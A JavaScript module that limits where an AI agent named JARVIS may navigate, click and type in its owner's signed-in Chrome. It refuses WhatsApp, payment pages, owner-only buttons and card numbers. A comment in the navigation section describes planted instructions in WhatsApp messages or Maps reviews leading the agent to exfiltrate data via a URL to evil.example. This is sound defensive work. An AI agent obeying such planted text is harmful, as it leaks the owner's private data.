/**
 * Where JARVIS may click and type in the owner's Chrome.
 *
 * The bridge's original rule was all or nothing: no acting tools at all, or
 * (with writes) clicking anywhere, in a browser signed in to mail and banking.
 * The Lead Agents owner needs JARVIS to work inside site builders (Lovable and
 * similar) and to search Google, and nothing else. So acting is scoped to a
 * list of sites, and two kinds of page are refused whatever the setting:
 *
 *   WhatsApp  — the owner presses Send on every client message (CLAUDE.md 2),
 *               and in a chat a click or an Enter can send.
 *   Payments  — billing, upgrade, checkout and subscription pages, and payment
 *               providers, so a credit or plan is never bought by an agent.
 *
 * It also decides where each helper may navigate (NAVIGATE_SITES below).
 */
import { vetTarget } from './net.mjs'

/**
 * The default list. An entry matches that exact host and its "www."; a
 * leading "*." also matches every subdomain.
 *
 * google.com is not on it any more. The Lead Finder only reads Maps (it has
 * no click or type tools), and on Google a click can be public and in the
 * owner's name: a review, a rating, an edit suggested to a business listing.
 * The owner can still add it in the settings.
 */
export const DEFAULT_ACT_SITES = [
  'lovable.dev',
  '*.lovable.app',
  'bolt.new',
  '*.bolt.new',
  'v0.app',
  'v0.dev',
  // Google AI Studio, the first builder in the chain. Exact host: it is not
  // the rest of google.com.
  'aistudio.google.com',
]

/**
 * Never clicked or typed in, whatever the list or the write setting says.
 * The same hosts settings.mjs never lets onto the list: WhatsApp in all its
 * forms (wa.me links, whatsapp.net, api.whatsapp.com) and payment providers.
 */
const NEVER_HOSTS = [
  /(^|\.)whatsapp\.com$/i,
  /(^|\.)whatsapp\.net$/i,
  /^api\.whatsapp\.com$/i,
  /(^|\.)wa\.me$/i,
  /(^|\.)paypal\.com$/i,
  /(^|\.)stripe\.com$/i,
  /^pay\.google\.com$/i,
  /^payments\.google\.com$/i,
]

/**
 * Words that mean selling, anywhere in the address: path, query or fragment
 * (a billing dialog can live at ?view=billing or #upgrade without a new path).
 */
const PAYMENT_WORDS =
  /(^|[/?#&=._-])(billing|pricing|checkout|upgrade|subscribe|subscription|subscriptions|payment|payments|plans?|purchase|buy|credits|topup|top-up)([/?#&=._-]|$)/i

// ---------------------------------------------------------------------------
// Where each helper may NAVIGATE (open a page), separate from where it may act.
//
// The Inbox reads WhatsApp messages and the Lead Finder reads Maps reviews:
// text strangers write. Instructions planted in that text could ask the agent
// to open https://evil.example/?d=<what it just read>, sending it out in the
// address, from the owner's signed-in Chrome. So each helper may open only the
// sites its job needs, and a helper with no list opens nothing.
//
// An entry is a host ("web.whatsapp.com"), any subdomain ("*.lovable.app"),
// a host with a path prefix ("www.google.com/maps"), or Google's numbered
// photo hosts ("lh*.googleusercontent.com"). "www." is the same host.
// ---------------------------------------------------------------------------

export const NAVIGATE_SITES = Object.freeze({
  'lead-finder': ['www.google.com/maps', 'maps.google.com', 'maps.app.goo.gl', 'goo.gl/maps', 'lh*.googleusercontent.com'],
  inbox: ['web.whatsapp.com'],
  'site-maker': ['lovable.dev', '*.lovable.app', 'bolt.new', '*.bolt.new', 'v0.app', 'v0.dev', 'aistudio.google.com', '*.netlify.app'],
})

function navigateEntryMatches(url, entry) {
  const host = normalHost(url.hostname).replace(/^www\./, '')
  const slash = entry.indexOf('/')
  const hostPart = (slash < 0 ? entry : entry.slice(0, slash)).replace(/^www\./, '')
  const pathPart = slash < 0 ? null : entry.slice(slash)
  let hostOk
  if (hostPart.startsWith('lh*.')) hostOk = new RegExp(`^lh\\d+\\.${hostPart.slice(4).replace(/\./g, '\\.')}$`).test(host)
  else if (hostPart.startsWith('*.')) hostOk = host === hostPart.slice(2) || host.endsWith(`.${hostPart.slice(2)}`)
  else hostOk = host === hostPart
  if (!hostOk || pathPart === null) return hostOk
  // A path prefix matches the path itself or anything below it: "/maps"
  // allows /maps and /maps/place/..., never /mapsevil.
  return url.pathname === pathPart || url.pathname.startsWith(`${pathPart}/`)
}

/**
 * Why the browser may not open `raw`, or null when it may.
 *
 * `allowedSites`: null for JARVIS himself (any public web page, as before);
 * an array for a helper (only those sites; empty = no navigation at all).
 * Everyone is refused non-web schemes (javascript:, file:, data:, chrome:),
 * addresses with a user name or password in them, and local or LAN addresses
 * (net.mjs's vetTarget: localhost, 127.x, 10.x, 192.168.x, the cloud metadata
 * address...): those reach this laptop and the home network, not the web.
 */
export function navigateProblem(raw, { allowedSites = null } = {}) {
  const value = String(raw ?? '').trim()
  if (value === 'back' || value === 'forward') {
    // History can lead anywhere the tab has been, so a helper opens addresses
    // directly instead.
    return allowedSites === null ? null : 'a helper opens pages by their address, not with back or forward'
  }
  let url
  try {
    url = vetTarget(value)
  } catch (err) {
    return err?.message === 'blocked host'
      ? 'that address is on this computer or the local network, which the browser is never sent to'
      : 'only web pages (http or https) are opened'
  }
  if (url.username || url.password) return 'an address with a user name or password in it is never opened'
  if (allowedSites === null) return null
  if (!allowedSites.length) return 'this helper has no sites it may open'
  if (allowedSites.some((entry) => navigateEntryMatches(url, entry))) return null
  return `this helper may only open: ${allowedSites.join(', ')}`
}

/** Reads JARVIS_BROWSER_ACT_SITES: unset = the default list, "none" or "" = off. */
export function actSitesFrom(value) {
  if (value === undefined) return [...DEFAULT_ACT_SITES]
  const v = String(value).trim()
  if (!v || v.toLowerCase() === 'none') return []
  return v
    .split(',')
    .map((s) => s.trim().toLowerCase())
    .filter(Boolean)
}

/** Lower-case, without a trailing dot: "web.whatsapp.com." is web.whatsapp.com. */
export const normalHost = (host) => String(host ?? '').toLowerCase().replace(/\.+$/, '')

function hostMatches(host, entry) {
  const h = normalHost(host).replace(/^www\./, '')
  if (entry.startsWith('*.')) {
    const base = entry.slice(2)
    return h === base || h.endsWith(`.${base}`)
  }
  return h === entry.replace(/^www\./, '')
}

/**
 * Why an action may not happen on the page at `url`, or null when it may.
 * `allowWrites` (the old full switch) lifts the site list, never the two
 * permanent refusals.
 */
export function actionProblem(url, { allowWrites = false, actSites = [] } = {}) {
  let page
  try {
    page = new URL(String(url ?? ''))
  } catch {
    return 'the page address could not be read, so nothing is clicked or typed'
  }
  if (!/^https?:$/.test(page.protocol)) return 'clicking and typing only happen on web pages'
  const host = normalHost(page.hostname)
  if (NEVER_HOSTS.some((re) => re.test(host))) {
    return host.includes('whatsapp') || /(^|\.)wa\.me$/.test(host)
      ? 'JARVIS never clicks or types in WhatsApp: the owner reads and sends every message'
      : 'JARVIS never acts on payment sites'
  }
  if (PAYMENT_WORDS.test(`${page.pathname}${page.search}${page.hash}`)) {
    return 'this is a billing, upgrade or checkout page: only the owner acts here'
  }
  if (allowWrites) return null
  if (!actSites.some((entry) => hostMatches(host, entry))) {
    return `clicking and typing are only allowed on: ${actSites.join(', ') || 'no sites'}`
  }
  return null
}

/** The URL of a tab, from a tabs_context reply; null when it is not listed. */
export function tabUrl(reply, tabId) {
  const blocks = reply?.result?.content
  if (!Array.isArray(blocks)) return null
  for (const block of blocks) {
    if (block?.type !== 'text' || typeof block.text !== 'string') continue
    try {
      const parsed = JSON.parse(block.text)
      const tab = (parsed?.availableTabs ?? []).find((t) => Number(t.tabId) === Number(tabId))
      if (tab?.url) return tab.url
    } catch {
      /* the prose blocks: not needed, the JSON one carries the url */
    }
  }
  return null
}

/** Demo links a builder agent may record: the builders' own hosts and free hosts. */
const DEMO_HOSTS = ['*.lovable.app', 'lovable.dev', '*.bolt.new', 'bolt.new', '*.vercel.app', 'v0.app', 'v0.dev', '*.netlify.app', '*.github.io', 'aistudio.google.com']

/**
 * Words in an address's query or fragment that mean it carries a key.
 * Lovable's "Open preview" link has one (__lovable_token=…), and anyone
 * holding that link can open a private preview: it is never saved to a lead
 * or shown in a report.
 */
const SECRET_PARAM = /(^|[?&#;])[^=&#]*(token|secret|key|auth|session|signature|sig|receipt|code)[^=&#]*=/i

export function demoLinkProblem(url) {
  let u
  try {
    u = new URL(String(url ?? ''))
  } catch {
    return 'that is not a web address'
  }
  if (u.protocol !== 'https:') return 'a demo link must start with https://'
  if (!DEMO_HOSTS.some((entry) => hostMatches(u.hostname, entry))) {
    return `a demo link must be on ${DEMO_HOSTS.join(', ')}`
  }
  if (u.username || u.password || SECRET_PARAM.test(`${u.search}${u.hash}`)) {
    return 'that address carries an access token; save the project address from the address bar instead (without ?__lovable_token= or similar)'
  }
  return null
}

// ---------------------------------------------------------------------------
// What is clicked and typed
// ---------------------------------------------------------------------------

/**
 * Controls only the owner presses: spending, publishing, signing in and
 * connecting integrations, and anything that speaks publicly in the owner's
 * name (a review, a rating, a post, a reply, a suggested edit to a business
 * listing, following or reporting someone). Read from the element's own label
 * (its accessible name), because a builder's upgrade dialog or an embedded
 * checkout does not change the page address.
 *
 * Send and submit are here too: in general an agent sends with the Return
 * key. A site builder that needs its send button gets ONE narrow exception
 * below. API keys, Google Drive, Remix, Copy app and a builder's Database tab
 * are the owner's too: each adds a key, an integration or a second project.
 */
const OWNER_ONLY_LABEL =
  /\b(upgrade|buy|purchase|subscribe|subscription|pay|payment|checkout|billing|credits?|top[ -]?up|pricing|publish|deploy|go live|share|invite|sign ?in|log ?in|sign ?up|register|connect|supabase|github|delete|remove project|transfer|write a review|reviews?|rate|rating|suggest an edit|edit|post|submit|send|save|follow|report|claim this business|add a photo|reply|api ?keys?|drive|remix|copy app|database)\b/i

/**
 * The only owner-only labels an agent may press: one per site builder, the
 * exact button that sends its prompt, on that builder's own site, and only
 * for the Site Maker (as a background job, whose browser knows it is the Site
 * Maker). Looked at on 2026-12-03: AI Studio's button is "Send", Bolt's is
 * "Send message". Lovable takes the Return key, so it needs none.
 */
export const BUTTON_EXCEPTIONS = Object.freeze([
  Object.freeze({ agent: 'site-maker', host: 'aistudio.google.com', role: 'button', name: 'Send' }),
  Object.freeze({ agent: 'site-maker', host: 'bolt.new', role: 'button', name: 'Send message' }),
])

/** The role and accessible name of the element a read_page line describes: `button "Send" [ref_13]`. */
export function controlOf(label) {
  const m = /^\s*([a-z]+)\s+"([^"]*)"/i.exec(String(label ?? ''))
  return m ? { role: m[1].toLowerCase(), name: m[2] } : null
}

/**
 * Why an agent may not press this control, or null. `host` is the page's
 * host and `agent` the helper asking (null for JARVIS himself): only a
 * listed exception, exactly, opens an owner-only label.
 */
export function labelProblem(label, { host = null, agent = null } = {}) {
  const m = OWNER_ONLY_LABEL.exec(String(label ?? ''))
  if (!m) return null
  const control = controlOf(label)
  const h = normalHost(host ?? '').replace(/^www\./, '')
  const allowed =
    control &&
    BUTTON_EXCEPTIONS.some((e) => e.agent === agent && e.host === h && e.role === control.role && e.name === control.name)
  if (allowed) return null
  return `"${m[0]}" is a control only the owner uses (spending, publishing, signing in, integrations, or speaking publicly in the owner's name)`
}

/** A run of 13 to 19 digits, with spaces or dashes between them. */
const DIGIT_RUN = /(\+?)((?:\d[ -]?){12,18}\d)/g

/** The checksum every payment card number passes (Luhn). */
function luhn(digits) {
  let sum = 0
  for (let i = 0; i < digits.length; i++) {
    let d = Number(digits[digits.length - 1 - i])
    if (i % 2 === 1) {
      d *= 2
      if (d > 9) d -= 9
    }
    sum += d
  }
  return sum % 10 === 0
}

/**
 * Card numbers are never typed by an agent. A run of 13 to 19 digits that
 * passes the card checksum is refused; a number written with a leading "+"
 * is a phone number and is let through.
 */
export function typedProblem(text) {
  for (const m of String(text ?? '').matchAll(DIGIT_RUN)) {
    if (m[1] === '+') continue
    const digits = m[2].replace(/\D/g, '')
    if (digits.length >= 13 && digits.length <= 19 && luhn(digits)) return 'card or account numbers are never typed by an agent'
  }
  return null
}

/** A Google Maps place page: the only page chrome_page_photos reads. */
export function isMapsPlace(url) {
  try {
    const u = new URL(String(url ?? ''))
    const host = normalHost(u.hostname).replace(/^www\./, '')
    // google.com, google.co.id, google.com.sa, google.de: nothing after the
    // country part, so google.com.evil.com is not Google.
    const google = /^google\.(com|[a-z]{2}|co\.[a-z]{2}|com\.[a-z]{2})$/.test(host)
    return u.protocol === 'https:' && google && u.pathname.startsWith('/maps/place/')
  } catch {
    return false
  }
}

/** All the text in an extension reply. */
export function textOf(reply) {
  const blocks = reply?.result?.content
  return Array.isArray(blocks) ? blocks.map((b) => (typeof b?.text === 'string' ? b.text : '')).join('\n') : ''
}

/** The id of the tab a tabs_create reply opened, or null. */
export function newTabId(reply) {
  const text = textOf(reply)
  try {
    const parsed = JSON.parse(text.split('\n')[0])
    if (typeof parsed?.tabId === 'number') return parsed.tabId
  } catch {
    /* prose: read below */
  }
  const m = /tab(?:\s*id|Id)?["\s:]+(\d{3,})/i.exec(text)
  return m ? Number(m[1]) : null
}
